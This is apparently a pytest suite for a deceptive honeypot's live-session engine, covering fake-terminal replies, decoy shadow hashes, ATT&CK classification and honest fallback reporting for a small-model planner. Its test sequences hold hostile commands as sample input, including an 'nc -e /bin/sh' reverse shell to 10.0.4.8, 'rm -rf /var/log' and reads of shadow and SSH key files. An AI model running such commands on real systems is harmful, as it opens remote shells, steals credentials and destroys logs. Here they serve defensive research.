"""Tests for the contained, non-executing live-session engine."""

from __future__ import annotations

import sys
import tempfile
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from gnsr.common.paths import PROCESSED_DIR  # noqa: E402
from gnsr.honeypot.live_session import LiveSessionEngine, VirtualHost  # noqa: E402
from gnsr.honeypot.semantic import SemanticArm  # noqa: E402


@pytest.fixture(scope="module")
def engine() -> LiveSessionEngine:
    """Hermetic: the semantic arm is off so the suite never needs a model server."""
    return LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="test-live", semantic=False
    )


def test_pipeline_classifies_and_returns_fake_terminal_response(engine) -> None:
    turn = engine.process("whoami")
    assert turn.session_id == "test-live"
    assert turn.index == 0
    assert turn.command == "whoami"
    assert turn.response == "root"
    assert turn.verdict in {"certain", "ambiguous", "unknown"}
    assert turn.action
    assert turn.latency_ms >= 0
    assert engine.host.history == ["whoami"]


def test_response_action_changes_only_virtual_host_state() -> None:
    """An action changes the VIRTUAL surface, and only the virtual surface.

    Task 4.15 changed what the credential surface reveals. `/etc/shadow` is now always
    present, because a real root sees it and hiding it was itself a tell. The revelation is
    the CONTENT: every account ships locked, and the credential surface is what turns the
    root and deploy hashes into crackable ones.
    """
    host = VirtualHost()
    assert "shadow" in host.run("ls /etc")              # a real host has one
    assert "root:*:" in host.run("cat /etc/shadow")     # ...but every account is locked
    host.apply_action("expose_credential_store")
    assert "root:$6$" in host.run("cat /etc/shadow")    # now the hashes are worth stealing


def test_commands_are_data_not_shell_execution() -> None:
    """A compound command is SPLIT and each stage answered from the fake tables.

    It is never handed to an interpreter. Task 4.15 added the splitting because answering
    `command not found` for `whoami; id` is the compound-command simulation failure the 2026
    SoK (arXiv:2510.25939) names as unsolved. What this test pins is that the effect stays
    virtual: the marker is created in the fake filesystem and NOWHERE else.
    """
    target = Path(tempfile.gettempdir()) / "gnsr-real-marker-must-not-exist"
    target.unlink(missing_ok=True)
    host = VirtualHost()
    result = host.run(f"whoami; touch {target.as_posix()}")
    assert result.splitlines()[0] == "root"      # both stages ran, in order
    assert not target.exists(), "the honeypot must never touch the real filesystem"


def test_fake_file_operations_do_not_modify_any_files() -> None:
    """A real shell is SILENT on success, so `touch` must print nothing.

    The old surface narrated ("no filesystem was changed"), and narrating was the tell. The
    effect is real but virtual: the file appears in a later listing and nowhere else.
    """
    host = VirtualHost()
    assert host.run("touch /tmp/marker") == ""
    assert "/tmp/marker" in host.files
    assert "marker" in host.run("ls /tmp")
    assert host.run("cat /tmp/marker") == ""


def test_input_is_bounded_to_one_line(engine) -> None:
    """Round D: the bounds ANSWER instead of raising.

    A limit that announces itself is a fingerprint: the old code raised out of `process()`,
    so the interactive path dropped the session and the exec path printed "Input rejected:
    ..." — a sentence no shell says. The bounds are still enforced (an over-long line never
    reaches the pipeline), but the surface answers the way a shell does.
    """
    from gnsr.honeypot.live_session import MAX_COMMAND_LENGTH

    over = engine.process("x" * (MAX_COMMAND_LENGTH + 1))
    assert "Argument list too long" in over.response
    # Control characters are stripped the way a tty strips them, and the line still runs.
    assert "root" in engine.process("whoami\x1b[2J").response
    # An empty line is a turn with no output — a prompt, not an error.
    assert engine.process("   ").response == ""


# ---------------------------------------------------------------------------
# Deception coherence — the research variable
# ---------------------------------------------------------------------------
def test_coherence_accepts_either_the_behaviour_or_the_goal() -> None:
    """A surface is coherent if it is plausible for the behaviour OR the inferred goal.

    The strict Task 4.4 basis is the observed family. The goal basis exists because the
    token coarsening cannot see a command's target: `cat /etc/shadow` is `file_ops` by
    token but credential access by goal, so both a file share and a credential store are
    plausible surfaces for it.
    """
    host = VirtualHost()
    # strict behavioural basis
    assert host.is_coherent("expose_file_share", family="file_ops") is True
    assert host.is_coherent("expose_shell", family="shell") is True      # shell -> execution
    # goal basis: the tactic says credential access even though the token says file_ops
    assert host.is_coherent("expose_credential_store", family="file_ops") is False
    assert host.is_coherent("expose_credential_store", family="file_ops",
                            tactic="credential-access") is True
    # neither basis holds
    assert host.is_coherent("present_persistence_hook", family="file_ops") is False
    # stall and terminate elicit nothing, so they can never be coherent
    assert host.is_coherent("stall", family="file_ops") is False
    assert host.is_coherent("terminate", family="file_ops") is False
    assert host.is_coherent(None, family="file_ops") is False


def test_render_applies_the_surface_before_answering() -> None:
    """Regression: the policy must be visible in the reply the attacker is waiting on.

    `run` alone answers from a command-keyed table, so the computed policy could only
    ever change FUTURE listings — the honeypot read as inert and produced no visible
    deception. `render` applies the action first.
    """
    assert "root:*:" in VirtualHost().run("cat /etc/shadow")     # locked by default
    host = VirtualHost()
    rendered = host.render("cat /etc/shadow", action="expose_credential_store",
                           family="file_ops", tactic="credential-access")
    assert "root:$6$" in rendered
    assert "expose_credential_store" in host.revealed


def test_render_withholds_an_incoherent_deception() -> None:
    host = VirtualHost()
    rendered = host.render("cat /etc/shadow", action="present_persistence_hook",
                           family="file_ops")
    assert "root:*:" in rendered            # still locked: the wrong surface was offered
    assert "root:$6$" not in rendered
    assert host.revealed == []


def test_coherent_deception_appends_a_breadcrumb() -> None:
    """The lure points at the next diagnostic step, which is the intelligence half.

    Round 5 moved this off the credential surface: its file is `/etc/shadow`, and a `#`
    comment in shadow is an impossible reply (shadow has no comment syntax) — the surface
    was caught writing one onto a hash line. The persistence surface carries the note
    instead, in a systemd unit where `#` comments are exactly what one finds.
    """
    host = VirtualHost()
    host.apply_action("present_persistence_hook")
    unit = host.run("cat /etc/systemd/system/backup-agent.service")
    assert "unit is writable by group adm" in unit


def test_shadow_is_immutable_and_never_carries_a_comment() -> None:
    """Round 5: `/etc/shadow` gained a `#` comment and rewrote hashes with no write.

    Both were impossible replies. The crackable hashes stay (they are the deception), but
    shadow never carries a comment, and the change is now explained by a password-change
    record in the auth log — where a real host logs exactly that event.
    """
    host = VirtualHost()
    locked = host.run("cat /etc/shadow")
    assert "root:*:" in locked
    assert "#" not in locked, "shadow has no comment syntax"

    host.apply_action("expose_credential_store")
    cracked = host.run("cat /etc/shadow")
    assert "root:$6$" in cracked
    assert "#" not in cracked, "shadow still has no comment syntax once revealed"
    assert len(cracked.splitlines()) == len(locked.splitlines()), \
        "the reveal must not change shadow's line count"
    assert "chauthtok" in host.run("cat /var/log/auth.log"), \
        "the hash change must be explained where a real host explains it"


# ---------------------------------------------------------------------------
# Intent surfacing
# ---------------------------------------------------------------------------
def test_turn_surfaces_the_inferred_intent(engine) -> None:
    turn = engine.process("cat /etc/shadow")
    assert turn.tactic_label, "an ATT&CK tactic label must reach the operator"
    assert turn.ttp and turn.ttp.startswith("T")
    assert turn.ttp_name
    assert turn.deception_applied in (True, False)


# ---------------------------------------------------------------------------
# Session accumulation
# ---------------------------------------------------------------------------
def test_session_accumulation_narrows_the_candidate_set() -> None:
    """The project's core question: does belief narrow as evidence accumulates?"""
    local = LiveSessionEngine.from_artifacts(PROCESSED_DIR, session_id="narrow",
                                             semantic=False)
    first = local.process("whoami")
    last = first
    for command in ("cat /etc/shadow", "sudo -l", "ps aux", "ip route",
                    "rm -rf /var/log", "nc -e /bin/sh 10.0.4.8 4444"):
        last = local.process(command)
    assert last.survivors < first.survivors


# ---------------------------------------------------------------------------
# Semantic arm (opt-in; skipped when the index or the embedding server is absent)
# ---------------------------------------------------------------------------
@pytest.fixture(scope="module")
def semantic_engine():
    arm = SemanticArm.load(PROCESSED_DIR)
    if not arm.available:
        pytest.skip("no embedding index present")
    if not arm.scores("whoami"):
        pytest.skip("embedding server unavailable")
    return LiveSessionEngine.from_artifacts(PROCESSED_DIR, session_id="sem", semantic=True)


def test_semantic_arm_is_used_and_fixes_the_shadow_verdict(semantic_engine) -> None:
    """The granular attributes cannot see the target; the semantic arm can.

    Task 4.3 measured embeddings as the strongest single arm, so the live path fuses
    them rather than running granular alone.
    """
    turn = semantic_engine.process("cat /etc/shadow")
    assert turn.semantic_used is True
    assert turn.ttp == "T1003.008"


def test_semantic_arm_outweighs_a_wrong_granular_top(semantic_engine) -> None:
    """Regression: at an even fusion the granular layer's WRONG top won.

    For `secretsdump.py -just-dc` the granular layer leads with T1070.004 (possibility
    0.691) while the semantic arm leads with the correct T1003.004 (cosine 0.669). At a
    50/50 split the wrong one narrowly won and the honeypot served a defence-evasion
    surface. The weight follows the Task 4.3 measurement (~2:1 for the semantic arm).
    """
    turn = semantic_engine.process("secretsdump.py -just-dc")
    assert turn.semantic_used is True
    assert turn.ttp == "T1003.004"
    assert turn.action == "expose_credential_store"


def test_fusion_weight_favours_the_measured_stronger_arm() -> None:
    """The granular signal carries less than half the weight, per Task 4.3."""
    engine = LiveSessionEngine.from_artifacts(PROCESSED_DIR, session_id="alpha",
                                              semantic=False)
    assert 0.0 < engine.alpha < 0.5


def test_reported_confidence_is_the_calibrated_consensus(engine) -> None:
    """Task 4.7 measured the max-product possibility as overconfident by ECE 0.632 while the
    similarity-weighted consensus reaches 0.022, so the consensus is the reported belief.

    The possibility is still carried separately because it ranks better and drives the
    planner — two aggregations, two jobs.
    """
    turn = engine.process("cat /etc/shadow")
    assert 0.0 <= turn.confidence <= 1.0
    assert 0.0 <= turn.possibility <= 1.0
    assert turn.confidence <= turn.possibility


def test_exit_closes_only_the_logical_session(engine) -> None:
    turn = engine.process("exit")
    assert turn.closed is True
    assert engine.closed is True
    with pytest.raises(RuntimeError, match="session is closed"):
        engine.process("whoami")


# ---------------------------------------------------------------------------
# Round 5: the verdict the operator sees must be the SESSION verdict
# ---------------------------------------------------------------------------
def test_session_verdict_certain_when_survivors_collapse(engine) -> None:
    """The dashboard CLASSIFICATION MIX bug (Round 5): the published `verdict` was
    the PER-COMMAND fused label, whose mu >= 9/10 test is essentially never true for
    a single short command — so a session whose survivor set had collapsed to ONE
    candidate 365 times still read `ambiguous` on every turn. The published label is
    now the SESSION verdict (certain iff survivors <= CERTAIN_SURVIVORS), and the
    per-command label rides along as `command_verdict`."""
    local = LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="verdict-wiring", semantic=False)
    last = None
    certain_seen = False
    for command in ("whoami", "cat /etc/shadow", "sudo -l", "cat /root/.ssh/id_rsa",
                    "cat /root/.ssh/authorized_keys", "ssh-keygen -t rsa",
                    "nc -e /bin/sh 10.0.4.8 4444"):
        last = local.process(command)
        if last.survivors <= 2:
            certain_seen = True
            assert last.verdict == "certain", (
                f"survivors={last.survivors} but verdict={last.verdict!r}: the "
                "published label must follow the session collapse")
        else:
            assert last.verdict == "ambiguous"
    assert certain_seen, "this sequence must drive the survivor set to <= 2"
    assert last is not None and last.verdict == "certain"
    assert last.command_verdict in {"certain", "ambiguous", "unknown"}
    assert last.as_dict()["command_verdict"] == last.command_verdict


def test_refusal_turn_carries_both_verdicts_as_unknown(engine) -> None:
    """A turn with no observation to classify is `unknown` on BOTH channels."""
    blank = LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="refusal", semantic=False)
    turn = blank.process("")
    assert turn.verdict == "unknown"
    assert turn.command_verdict == "unknown"


# ---------------------------------------------------------------------------
# Round 6: WHO decides the deception — the deterministic policy, or the model?
# ---------------------------------------------------------------------------
class _Proposal:
    def __init__(self, technique_id: str, confidence: float) -> None:
        self.technique_id = technique_id
        self.confidence = confidence


class _StubReasoner:
    """A stand-in for the SLM: always proposes one catalogue key."""

    name = "stub-slm"

    def __init__(self, key: str, confidence: float = 0.9) -> None:
        self.key, self.confidence = key, confidence

    def is_available(self) -> bool:
        return True

    def propose(self, command, candidates, context=None):
        return [_Proposal(self.key, self.confidence)]


def test_default_planner_is_the_deterministic_policy() -> None:
    """With no SLM, the policy decides — and the engine says so."""
    local = LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="planner-default", semantic=False)
    assert local.slm_planner is False
    assert local.planner_name == "policy"


def test_slm_planner_hands_the_decision_to_the_model() -> None:
    """`slm_planner=True` swaps the DECISION role to the model, bounded by the catalogue.

    This is the Round 6 ablation: the same engine, the same classifier, the same session —
    only the chooser of the deception action changes.
    """
    stub = _StubReasoner("present_persistence_hook")
    local = LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="planner-slm", semantic=False,
        slm=stub, slm_planner=True)
    assert local.slm_planner is True
    assert local.planner_name.startswith("slm+")

    turn = local.process("whoami")
    assert turn.action == "present_persistence_hook"
    # The action really landed on the surface: the model's choice is observable.
    assert "persistence" in local.host.exposures


def test_slm_planner_rejects_a_key_outside_the_catalogue() -> None:
    """An invented action key is rejected exactly like an invented technique id."""
    from gnsr.honeypot.response import ACTIONS_BY_KEY

    stub = _StubReasoner("definitely_not_an_action")
    local = LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="planner-bad", semantic=False,
        slm=stub, slm_planner=True)
    turn = local.process("whoami")
    assert turn.action in ACTIONS_BY_KEY


def test_slm_planner_without_a_reasoner_stays_policy() -> None:
    """A missing model must not crash or silently pretend: the policy decides."""
    local = LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="planner-noslm", semantic=False, slm_planner=True)
    assert local.slm_planner is False
    assert local.planner_name == "policy"


def test_slm_planner_falls_back_when_the_model_errors() -> None:
    """A dead model leaves the policy deciding — the rig never dies with the SLM."""
    class _Boom(_StubReasoner):
        def propose(self, command, candidates, context=None):
            raise RuntimeError("ollama down")

    local = LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="planner-boom", semantic=False,
        slm=_Boom("present_persistence_hook"), slm_planner=True)
    turn = local.process("whoami")
    assert turn.action, "a reply must still be produced"


# ---------------------------------------------------------------------------
# Round 6b: the two roles are INDEPENDENT, and every fallback is NAMED
# ---------------------------------------------------------------------------
def test_planner_only_rig_keeps_the_classifier_granular() -> None:
    """`--slm-planner` alone: the model decides the deception, the ranking arm stays OFF.

    With the ranking arm on, the model perturbs the very verdict the planner is judging, so
    "the model chose this action" and "the model changed what there was to choose from"
    cannot be separated. The two roles are therefore wired independently.
    """
    stub = _StubReasoner("present_persistence_hook")
    local = LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="planner-only", semantic=False,
        planner_reasoner=stub, slm_planner=True)
    assert local.slm_planner is True
    assert local.ranking_arm is False, "the ranking arm must stay off in a planner-only rig"
    assert local.slm is None

    turn = local.process("whoami")
    assert turn.action == "present_persistence_hook"
    assert turn.planner.startswith("slm+")


def test_both_roles_can_be_enabled_together() -> None:
    stub = _StubReasoner("present_persistence_hook")
    local = LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="planner-both", semantic=False,
        slm=stub, planner_reasoner=stub, slm_planner=True)
    assert local.slm_planner is True
    assert local.ranking_arm is True


def test_slm_planner_prefers_the_choose_role_over_propose() -> None:
    """`choose` is the decision role; `propose` is an ATT&CK re-rank and must not be used."""
    class _Chooser:
        name = "chooser"

        def is_available(self) -> bool:
            return True

        def choose(self, prompt, options, context=None):
            return [_Proposal("degrade_defences", 0.9)]

        def propose(self, command, candidates, context=None):
            return [_Proposal("expose_shell", 0.9)]     # must NOT be reached

    local = LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="planner-choose", semantic=False,
        planner_reasoner=_Chooser(), slm_planner=True)
    assert local.process("whoami").action == "degrade_defences"


def test_silent_fallback_is_named_not_published_as_the_model() -> None:
    """The defect this closes: a configured SLM planner that fell back published the
    POLICY's decision under the model's name. The per-turn decider is now honest."""
    class _Silent(_StubReasoner):
        def propose(self, command, candidates, context=None):
            return []

    local = LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="planner-silent", semantic=False,
        planner_reasoner=_Silent("stall"), slm_planner=True)
    assert local.planner_name.startswith("slm+")        # configured for the SLM
    turn = local.process("whoami")
    assert turn.planner == "policy"                     # but the POLICY decided
    assert turn.planner_fallback == "no_proposals"
    assert turn.as_dict()["planner_fallback"] == "no_proposals"


def test_out_of_catalogue_choice_is_named() -> None:
    """An invented action key is a hallucination — bounded, and reported as such."""
    local = LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="planner-invented", semantic=False,
        planner_reasoner=_StubReasoner("nuke_everything"), slm_planner=True)
    turn = local.process("whoami")
    assert turn.planner == "policy"
    assert turn.planner_fallback == "out_of_catalogue"


def test_model_error_is_named_and_the_turn_still_answers() -> None:
    """A dead model bounds the turn (the reasoner's own timeout raises here) and the
    session continues under the policy — the rig cannot be broken by a bad model reply."""
    class _Boom(_StubReasoner):
        def propose(self, command, candidates, context=None):
            raise RuntimeError("ollama down")

    local = LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="planner-boom2", semantic=False,
        planner_reasoner=_Boom("stall"), slm_planner=True)
    turn = local.process("whoami")
    assert turn.planner == "policy"
    assert turn.planner_fallback == "error:RuntimeError"
    assert turn.action and turn.response


# ---------------------------------------------------------------------------
# Round 7c: "the semantic arm contributed nothing" has four causes and they
# all used to report the same bare `semantic_used=False`.
# ---------------------------------------------------------------------------
def test_semantic_status_names_why_the_arm_was_absent() -> None:
    local = LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="sem-disabled", semantic=False)
    turn = local.process("whoami")
    assert turn.semantic_used is False
    assert turn.semantic_status == "disabled", "not configured must say so"

    class _Dead:
        available = True
        last_error = "ConnectionError"

        def scores(self, query: str, top_k: int = 5) -> dict:
            return {}

    dead = LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="sem-dead", semantic=False)
    dead.semantic = _Dead()
    dead_turn = dead.process("whoami")
    assert dead_turn.semantic_used is False
    assert dead_turn.semantic_status == "failed:ConnectionError"
    assert dead_turn.as_dict()["semantic_status"] == "failed:ConnectionError"

    class _NoIndex:
        available = False
        last_error = None

        def scores(self, query: str, top_k: int = 5) -> dict:
            return {}

    empty = LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="sem-none", semantic=False)
    empty.semantic = _NoIndex()
    assert empty.process("whoami").semantic_status == "unavailable"
